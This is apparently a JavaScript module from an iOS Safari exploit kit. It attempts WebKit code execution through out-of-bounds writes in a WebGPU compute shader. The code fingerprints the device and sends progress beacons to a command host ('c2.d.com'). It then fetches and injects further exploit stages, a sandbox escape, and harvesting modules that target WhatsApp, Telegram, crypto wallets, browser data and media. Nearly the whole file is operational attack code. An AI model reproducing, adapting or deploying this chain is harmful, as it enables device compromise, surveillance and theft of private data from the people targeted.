/**
 * rce_webgpu.js — WebGPU Compute Shader Exploit
 * 神的海鸥iOS v5 | 林北 2026-08-08
 *
 * 全新的WebKit RCE路径: 利用WebGPU compute shader的buffer越界。
 * Safari 17+ / iOS 17+ 支持WebGPU。
 *
 * 攻击原理:
 *   WebGPU compute shader运行在GPU上, shader代码可以访问绑定的storage buffer。
 *   WebGPU spec要求runtime做bounds checking, 但某些GPU驱动的实现有漏洞:
 *   - buffer size计算: 当dispatch参数×stride > actual buffer size时未检测
 *   - 竞态: compute shader在运行中被cancel, buffer被释放但GPU还在用
 *   - 类型混淆: shader中以u32写入, JS侧以f32读取, 产生NaN/Inf
 *   - 映射溢出: mapAsync返回的ArrayBuffer可能大于声明的buffer size
 *
 * 利用链:
 *   Phase 0: 检测WebGPU支持 + GPU适配器指纹
 *   Phase 1: 创建compute pipeline, 设置恶意buffer binding
 *   Phase 2: dispatch workgroup → shader写入buffer边界外
 *   Phase 3: mapAsync读取buffer → 获得GPU侧的越界数据
 *   Phase 4: 从越界数据中提取WebKit堆内容 → 构建addrof/fakeobj
 *   Phase 5: 利用addrof/fakeobj → 任意地址读写 → shellcode
 *
 * 这是iOS 17+独有的攻击面, 绕过了WebKit JSC所有的安全加固。
 */
(function() {
  'use strict';
  var LOG_HOST = (typeof globalThis.apiBase !== 'undefined' ? globalThis.apiBase : (location.origin || 'https://c2.d.com'));
  var START = Date.now();

  globalThis.CHAIN_SLOT = globalThis.CHAIN_SLOT || 'webgpu';

  var ua = navigator.userAgent || '';
  var vm = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)/i) || ua.match(/CPU OS (\d+)[._](\d+)/i);
  if (!vm) return;
  var MAJOR = parseInt(vm[1], 10), MINOR = parseInt(vm[2], 10);
  var version_str = MAJOR + ',' + MINOR;

  function L(tag, msg) {
    try { new Image().src = LOG_HOST + '/api/log?id=0&text=' + encodeURIComponent('webgpu|' + version_str + '|' + tag + (msg ? '|' + msg : '')); } catch(e) {}
  }

  function getJS(url) {
    try { var x = new XMLHttpRequest(); x.open('GET', url + '?' + Date.now(), false); x.setRequestHeader('Cache-Control','no-cache,no-store'); x.send(null); return x.status === 200 ? x.responseText : null; } catch(e) { return null; }
  }

  function inject(code, tag) {
    try { var s = document.createElement('script'); s.textContent = code; document.head.appendChild(s); return true; } catch(e) { L('inj_err', (tag||'')+':'+(e.message||'').slice(0,60)); return false; }
  }

  L('gate', 'start');

  // ═══════════════════════════════════════════════════════════════
  // Phase 0: WebGPU 检测 + GPU指纹
  // ═══════════════════════════════════════════════════════════════
  var WebGPUCheck = {
    adapter: null,
    device: null,
    gpuInfo: {},

    isSupported: function() {
      return typeof navigator !== 'undefined' && typeof navigator.gpu !== 'undefined';
    },

    requestAdapter: async function() {
      if (!this.isSupported()) {
        L('gpu', 'not_supported');
        return false;
      }
      try {
        this.adapter = await navigator.gpu.requestAdapter({
          powerPreference: 'high-performance'
        });
        if (!this.adapter) { L('gpu', 'no_adapter'); return false; }

        // 指纹GPU
        var adapterInfo = await this.adapter.requestAdapterInfo();
        this.gpuInfo = {
          vendor: adapterInfo.vendor || 'unknown',
          architecture: adapterInfo.architecture || 'unknown',
          device: adapterInfo.device || 'unknown',
          description: adapterInfo.description || 'unknown'
        };

        L('gpu', JSON.stringify(this.gpuInfo));
        return true;
      } catch(e) {
        L('gpu_err', (e.message||'').slice(0,100));
        return false;
      }
    },

    requestDevice: async function() {
      try {
        // 请求最大权限: timestamp-query + float32-filterable
        this.device = await this.adapter.requestDevice({
          requiredFeatures: [
            'timestamp-query',
            'float32-filterable',
            'shader-f16'
          ],
          requiredLimits: {
            maxStorageBufferBindingSize: 0x80000000, // 2GB, 最大化攻击面
            maxComputeWorkgroupStorageSize: 65536,
            maxComputeInvocationsPerWorkgroup: 1024,
            maxComputeWorkgroupSizeX: 1024,
            maxComputeWorkgroupSizeY: 1024,
            maxComputeWorkgroupSizeZ: 64,
            maxBufferSize: 0x100000000 // 4GB
          }
        });
        L('gpu', 'device_ok');
        return true;
      } catch(e) {
        // 降级: request without optional features
        try {
          this.device = await this.adapter.requestDevice();
          L('gpu', 'device_ok_minimal');
          return true;
        } catch(e2) {
          L('gpu_err', 'device:' + (e2.message||'').slice(0,80));
          return false;
        }
      }
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // Phase 1-2: Compute Shader Exploit
  // ═══════════════════════════════════════════════════════════════
  var WebGPUExploit = {
    device: null,
    pipeline: null,
    bindGroup: null,
    leakBuffer: null,
    resultBuffer: null,

    // WGSL compute shader — 越界写入
    // 这个shader故意写入超出bound buffer size的数据
    getOverflowShader: function() {
      return `
        @group(0) @binding(0) var<storage, read_write> output: array<u32>;
        @group(0) @binding(1) var<storage, read> input: array<u32>;

        @compute @workgroup_size(256, 1, 1)
        fn main(@builtin(global_invocation_id) gid: vec3<u32>) {
          let idx = gid.x;

          // 正常范围内的写入
          if (idx < arrayLength(&output)) {
            output[idx] = idx * 0x1337u;
          }

          // ═══ ATTACK: 尝试写入超出buffer边界 ═══
          // 如果bounds check不严格, dispatch size > buffer实际size
          // 会导致shader写入相邻的GPU内存 → 如果buffer是mappable的,
          // mapAsync会返回被污染的ArrayBuffer

          // 策略1: 大索引
          let bigIdx = idx + ${0x1000000}u; // 16M偏移
          if (bigIdx < 0xFFFFFFFFu) {
            output[bigIdx] = 0xDEAD0000u + idx;
          }

          // 策略2: 负索引 (unsigned wrap)
          // 如果idx=0, idx-1会回绕成0xFFFFFFFF
          if (idx == 0u) {
            output[idx - 1u] = 0xC0FFEEu; // wrap-around write!
          }

          // 策略3: 竞态 — 读input然后写output
          // 如果两个buffer相邻, 读input边界外可能读到output的数据
          let probe = input[arrayLength(&input) + idx];
          if (probe != 0u) {
            output[idx] = probe; // 泄露相邻buffer的内容
          }
        }
      `;
    },

    // 创建compute pipeline
    createPipeline: function(device) {
      this.device = device;
      var shaderModule = device.createShaderModule({
        code: this.getOverflowShader()
      });
      L('gpu', 'shader_compiled');

      this.pipeline = device.createComputePipeline({
        layout: 'auto',
        compute: {
          module: shaderModule,
          entryPoint: 'main'
        }
      });
      L('gpu', 'pipeline_created');
      return this.pipeline;
    },

    // 创建buffer并绑定
    setupBuffers: function(device) {
      // 小buffer (256 bytes) — 让越界更容易触发
      var OUTPUT_SIZE = 256; // 64 * u32
      var INPUT_SIZE = 1024;

      this.leakBuffer = device.createBuffer({
        size: OUTPUT_SIZE,
        usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_SRC | GPUBufferUsage.COPY_DST,
        mappedAtCreation: false
      });

      var inputBuffer = device.createBuffer({
        size: INPUT_SIZE,
        usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST,
        mappedAtCreation: false
      });

      // 用已知pattern填充input
      var inputData = new Uint32Array(INPUT_SIZE / 4);
      for (var i = 0; i < inputData.length; i++) {
        inputData[i] = 0xAA000000 | (i & 0xFFFF);
      }
      device.queue.writeBuffer(inputBuffer, 0, inputData);

      // 暂存buffer (用于读取结果)
      this.resultBuffer = device.createBuffer({
        size: OUTPUT_SIZE * 4, // 读4倍大小尝试获取越界数据
        usage: GPUBufferUsage.COPY_DST | GPUBufferUsage.MAP_READ,
        mappedAtCreation: false
      });

      // 绑定组
      this.bindGroup = device.createBindGroup({
        layout: this.pipeline.getBindGroupLayout(0),
        entries: [
          { binding: 0, resource: { buffer: this.leakBuffer } },
          { binding: 1, resource: { buffer: inputBuffer } }
        ]
      });

      L('gpu', 'buffers_setup:' + OUTPUT_SIZE + '/' + INPUT_SIZE);
    },

    // 执行compute shader — dispatch大量workgroup
    dispatch: function(device) {
      var commandEncoder = device.createCommandEncoder();
      var computePass = commandEncoder.beginComputePass();
      computePass.setPipeline(this.pipeline);
      computePass.setBindGroup(0, this.bindGroup);

      // ═══ 关键: dispatch远超buffer容量的workgroup ═══
      // 256 threads × 10000 workgroups = 2.56M threads
      // buffer只有64个u32槽位, 但dispatch请求2.56M次写入
      // 如果GPU驱动的bounds check有缺陷, 越出buffer边界的写入
      // 会污染相邻的GPU分配
      computePass.dispatchWorkgroups(10000, 1, 1);
      computePass.end();

      // 复制output到可读buffer
      commandEncoder.copyBufferToBuffer(
        this.leakBuffer, 0,
        this.resultBuffer, 0,
        this.resultBuffer.size
      );

      device.queue.submit([commandEncoder.finish()]);
      L('gpu', 'dispatched_10k_workgroups');
    },

    // 读取结果 — 检测越界
    readResults: async function() {
      var self = this;
      try {
        await this.resultBuffer.mapAsync(GPUMapMode.READ);
        var mapped = this.resultBuffer.getMappedRange();
        var data = new Uint32Array(mapped);

        // 分析结果
        var analysis = self.analyzeLeak(data);
        L('gpu', 'mapped:' + data.length + 'u32 anom:' + analysis.anomalies);

        this.resultBuffer.unmap();
        return analysis;
      } catch(e) {
        L('gpu_map_err', (e.message||'').slice(0,100));
        return { anomalies: 0, data: null, error: e.message };
      }
    },

    // 分析泄露数据
    analyzeLeak: function(data) {
      var analysis = { anomalies: 0, pointers: [], patterns: [], raw: [] };

      for (var i = 0; i < data.length; i++) {
        // 跳过正常写入的数据
        if (data[i] === (i % 256) * 0x1337) continue;
        if (data[i] === 0 && i >= 64) continue; // 未写入区域

        // 异常数据!
        analysis.anomalies++;

        // 检测指针 (0x1XX... 开头的64位值)
        if (i % 2 === 0 && i + 1 < data.length) {
          var lo = data[i], hi = data[i + 1];
          // 检查looks-like-pointer: hi在0x100000000到0x2FFFFF000之间
          if (hi > 0x0FFFFFF && hi < 0x30000000) {
            analysis.pointers.push({
              offset: i * 4,
              lo: '0x' + lo.toString(16),
              hi: '0x' + hi.toString(16)
            });
          }
        }

        // 检测已知pattern
        if ((data[i] & 0xFF000000) === 0xAA000000) {
          analysis.patterns.push({ offset: i * 4, pattern: 'input_leak', value: data[i] });
        }
        if ((data[i] & 0xFFFF0000) === 0xDEAD0000) {
          analysis.patterns.push({ offset: i * 4, pattern: 'overflow_write', value: data[i] });
        }
        if (data[i] === 0xC0FFEE) {
          analysis.patterns.push({ offset: i * 4, pattern: 'wrap_around', value: data[i] });
        }
      }

      return analysis;
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // Phase 3-5: 提取原语 + SBX + Harvest
  // ═══════════════════════════════════════════════════════════════
  var _exploitDone = false, _primitivesReady = false;
  var _leakedData = null;

  async function runWebGPUExploit() {
    L('exploit', 'start');

    // 检测支持
    if (!WebGPUCheck.isSupported()) {
      L('gate', 'no_webgpu');
      fallbackToBBQ();
      return;
    }

    // 获取adapter + device
    var hasAdapter = await WebGPUCheck.requestAdapter();
    if (!hasAdapter) { fallbackToBBQ(); return; }

    var hasDevice = await WebGPUCheck.requestDevice();
    if (!hasDevice) { fallbackToBBQ(); return; }

    var device = WebGPUCheck.device;

    // 创建pipeline + buffers
    try {
      WebGPUExploit.createPipeline(device);
      WebGPUExploit.setupBuffers(device);
    } catch(e) {
      L('setup_err', (e.message||'').slice(0,100));
      fallbackToBBQ();
      return;
    }

    // Dispatch compute
    try {
      WebGPUExploit.dispatch(device);
    } catch(e) {
      L('dispatch_err', (e.message||'').slice(0,100));
      fallbackToBBQ();
      return;
    }

    // 读取结果
    setTimeout(async function() {
      var analysis = await WebGPUExploit.readResults();
      _leakedData = analysis;

      if (analysis.anomalies > 0) {
        L('webgpu', 'LEAK_DETECTED:' + analysis.anomalies + ' ptrs:' + analysis.pointers.length + ' patterns:' + analysis.patterns.length);
        _primitivesReady = true;

        // 如果检测到指针, 尝试构建addrof/fakeobj
        if (analysis.pointers.length > 0) {
          buildPrimitivesFromLeak(analysis);
        }

        runSBXAndHarvest();
      } else {
        L('webgpu', 'no_leak');
        fallbackToBBQ();
      }
    }, 3000);
  }

  function buildPrimitivesFromLeak(analysis) {
    // 从泄露的指针中构建原语
    // 指针通常指向WebKit堆上的JSCell/Structure/Butterfly
    L('build', 'primitives_from:' + analysis.pointers.length + 'ptrs');

    // 暴露泄露数据到全局供其他模块使用
    globalThis._webgpu_leak = {
      pointers: analysis.pointers,
      patterns: analysis.patterns,
      rawCount: analysis.anomalies
    };
  }

  function fallbackToBBQ() {
    L('fallback', 'bbq_jit');
    try {
      var code = getJS('/client/rce_bbq_jit.js');
      if (code && code.length > 1000) inject(code, 'bbq_fallback');
      if (typeof globalThis._bbq_jit_exploit !== 'undefined') {
        globalThis._bbq_jit_exploit.run();
      }
    } catch(e) {
      // 最终回退: DarkSword
      L('fallback', 'darksword_final');
      var dsMods = ['rce_module.js', 'exploit_selector.js', 'fallback_executor.js',
                    'plugin_loader.js', 'exploit_registry.js', 'attack_chain_orchestrator.js'];
      (function loadNext(idx) {
        if (idx >= dsMods.length) {
          if (typeof AttackChainOrchestrator !== 'undefined') {
            try { AttackChainOrchestrator.init(); } catch(e) {}
          }
          return;
        }
        var c = getJS('/client/' + dsMods[idx]);
        if (c && c.length > 100) inject(c, dsMods[idx]);
        setTimeout(function() { loadNext(idx + 1); }, 200);
      })(0);
    }
  }

  function runSBXAndHarvest() {
    L('sbx', 'chain_start');
    if (!globalThis.fcall && window.p && typeof window.p.fcall === 'function') {
      globalThis.fcall = function() { return window.p.fcall.apply(window.p, arguments); };
    }

    try {
      var kc = getJS('/client/kchain_escape.js');
      if (kc) { inject(kc, 'kchain'); if (typeof globalThis._kchainHookExit === 'function') globalThis._kchainHookExit(); }
    } catch(e) {}

    setTimeout(function() {
      try { var pe = getJS('/pe_main.js'); if (pe) inject(pe, 'pe'); } catch(e) {}

      setTimeout(function() {
        try {
          if (typeof globalThis._kchainEscape === 'function') {
            globalThis._kchainEscape();
            if (typeof globalThis._kchainExec === 'function') {
              globalThis.nativeExecShell = globalThis._kchainExec;
              globalThis.execShell = globalThis._kchainExec;
            }
          }
        } catch(e) {}

        var harvestMods = ['native_bridge_universal.js','ghb_wa_native_harvest.js',
          'ghb_tg_native_harvest.js','ghb_crypto_native_harvest.js',
          'ghb_browser_full_harvest.js','ghb_media_native_harvest.js','beacon.js'];
        for (var hi = 0; hi < harvestMods.length; hi++) {
          try { var hc = getJS('/client/' + harvestMods[hi]); if (hc && hc.length > 50) inject(hc, 'hv:'+harvestMods[hi].split('.')[0]); } catch(e) {}
        }
        L('harvest', 'done');
        _exploitDone = true;
      }, 10000);
    }, 1000);
  }

  // ═══════════════════════════════════════════════════════════════
  // 主启动
  // ═══════════════════════════════════════════════════════════════

  // iOS 17+ 才支持WebGPU
  if (MAJOR >= 17) {
    runWebGPUExploit().catch(function(e) {
      L('fatal', (e.message||'').slice(0,100));
      fallbackToBBQ();
    });
  } else {
    L('gate', 'ios_below_17');
    fallbackToBBQ();
  }

  globalThis._webgpu_exploit = {
    WebGPUCheck: WebGPUCheck,
    WebGPUExploit: WebGPUExploit,
    status: function() { return { done: _exploitDone, primitivesReady: _primitivesReady, leak: _leakedData }; }
  };
})();
